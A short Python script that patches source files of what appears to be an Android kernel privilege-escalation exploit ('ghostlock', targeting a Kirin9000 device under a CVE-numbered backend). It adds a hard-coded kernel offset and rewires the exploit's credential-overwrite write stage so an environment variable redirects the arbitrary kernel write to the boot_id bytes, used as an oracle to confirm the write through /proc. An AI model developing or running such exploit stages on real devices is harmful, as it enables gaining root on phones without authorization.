"""Add a boot_id oracle: target &random_table[4].data so the write is readable
through /proc/sys/kernel/random/boot_id."""

p = r'E:\Kirin9000-43499\ghostlock-app\src\core\kernel\target.h'
s = open(p, encoding='utf-8').read()
if 'BOOT_ID_DATA_OFF' not in s:
    s = s.replace('    inline constexpr unsigned long long ASHMEM_MISC_FOPS_OFF = 0x03b97708ULL;',
                  '    inline constexpr unsigned long long ASHMEM_MISC_FOPS_OFF = 0x03b97708ULL;\n\n'
                  '    /* &random_table[4].data: the boot_id bytes, readable back through\n'
                  '     * /proc/sys/kernel/random/boot_id, so a write is observable. */\n'
                  '    inline constexpr unsigned long long BOOT_ID_DATA_OFF = 0x03b5e6f0ULL;', 1)
    open(p, 'w', encoding='utf-8', newline='\n').write(s)

p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
b = open(p2, encoding='utf-8').read()
old = """        Status got_root = retry_write_stage<M>(
                session, "W2: cred",
                session.addresses.data_alias(
                        ghostlock::kernel::KIMAGE_TEXT_BASE +
                        ghostlock::kernel::ASHMEM_MISC_FOPS_OFF), 2,"""
if old not in b:
    # the call may still carry the comm/cred form; locate by the stage string
    import re
    m = re.search(r'Status got_root = retry_write_stage<M>\(\s*\n\s*session, "W2: cred",\s*\n(?:.*\n){0,4}?\s*(\d+),', b)
    assert m, 'W2 target block not found'
    start = m.start()
    end = m.end()
    seg = b[start:end]
    new_seg = seg.replace('child_task + ghostlock::profile::task_cred_off()',
                          'w2_target') if 'child_task' in seg else seg
    b = b[:start] + new_seg + b[end:]
    print('note: W2 target block shape differs, inspect manually')
else:
    new = """        /* Oracle: GLK_TARGET_BOOTID rewrites the boot_id bytes instead, which
         * we can read back from /proc to prove the write landed. */
        const uintptr_t w2_target =
                std::getenv("GLK_TARGET_BOOTID") != nullptr
                    ? session.addresses.data_alias(
                              ghostlock::kernel::KIMAGE_TEXT_BASE +
                              ghostlock::kernel::BOOT_ID_DATA_OFF)
                    : session.addresses.data_alias(
                              ghostlock::kernel::KIMAGE_TEXT_BASE +
                              ghostlock::kernel::ASHMEM_MISC_FOPS_OFF);
        Status got_root = retry_write_stage<M>(
                session, "W2: cred", w2_target, 2,"""
    b = b.replace(old, new, 1)
    open(p2, 'w', encoding='utf-8', newline='\n').write(b)
    print('boot_id oracle added (GLK_TARGET_BOOTID)')
